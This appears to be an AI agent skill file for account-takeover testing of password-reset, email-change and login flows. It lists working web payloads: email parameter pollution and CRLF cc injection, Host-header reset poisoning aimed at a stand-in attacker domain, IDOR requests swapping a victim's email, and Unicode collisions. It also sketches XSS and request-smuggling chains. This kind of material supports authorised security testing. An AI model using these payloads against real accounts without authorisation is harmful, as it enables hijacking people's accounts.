---
name: account-takeover
description: "Account Takeover testing. Use when a password-reset, email-change, or login flow lets you influence where a reset token goes or whose account a request targets."
metadata:
  user-invocable: "true"
---

# Account Takeover

## Shortcut
Target the password-reset flow first. Try: (1) add a second email param or cc/bcc so the victim's reset mail also reaches you; (2) spoof `Host`/`X-Forwarded-Host` so the reset link points to your domain; (3) check the reset response body for the token; (4) IDOR the change-password/email API by swapping the userId/email. Secondary: steal a session via XSS on a cookie-scoped subdomain, or forge the change-email request via CSRF.

## Detection
- Register two accounts (victim, attacker). Trigger reset for the victim and watch every request/response in Burp.
- Reset token in the response JSON, in the `Referer` to third-party links, or derivable from time/userID = broken.
- False positives: a 200 on a tampered request that still emails the *original* address is not ATO. Confirm you actually control the token delivery or the account state changed.

## Payloads
Email parameter abuse (get the victim's reset to you):
```
email=victim@mail.com&email=hacker@mail.com          # param pollution
{"email":["victim@mail.com","hacker@mail.com"]}      # array
email=victim@mail.com%0a%0dcc:hacker@mail.com        # CRLF cc/bcc
email=victim@mail.com,hacker@mail.com                # separators: , space |
```
Host-header reset poisoning (link points to you):
```http
POST /reset.php HTTP/1.1
Host: attacker.tld
X-Forwarded-Host: attacker.tld
```
IDOR on change-password/email:
```
POST /api/changepass    {"email":"victim@email.com","password":"pwned"}
PUT  /api/user/<victim_id>   {"email":"attacker@evil.com"}
```
Username collision (whitespace-trim bug, CTFd CVE-2020-7245): register `"admin "`, reset it, token unlocks `admin`.
Unicode normalization: `demⓞ@gmail.com` normalizes to `demo@gmail.com` (use [unisub](https://github.com/tomnomnom/hacks/tree/master/unisub)).

## Bypasses
- Weak/predictable token: test for timestamp, userID, email, DOB, numeric-only, short (<6), reuse, no-expiry.
- Referer token leak: click the reset link, then any outbound link, check `Referer` for the token.
- Reset for your account, then replace only the token/email in the final URL with the victim's.

## Escalation & Impact
- Full ATO = critical. Demonstrate by logging in as the victim and showing an account-scoped identifier (not just a 200).
- Chain XSS on `*.domain.com` -> steal session cookie -> authenticate as victim.
- HTTP request smuggling (CL/TE) can mass-capture reset tokens/sessions -> mass ATO (HackerOne 737140, 771666).

## Tools
- Burp Suite (intercept reset flow, Repeater, Comparer for response diffs).
- [smuggler](https://github.com/defparam/smuggler) for the smuggling-based ATO variant.
- [Unicode pentester cheatsheet](https://gosecure.github.io/unicode-pentester-cheatsheet/) for normalization collisions.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Account%20Takeover
- 10 Password Reset Flaws - Anugrah SR
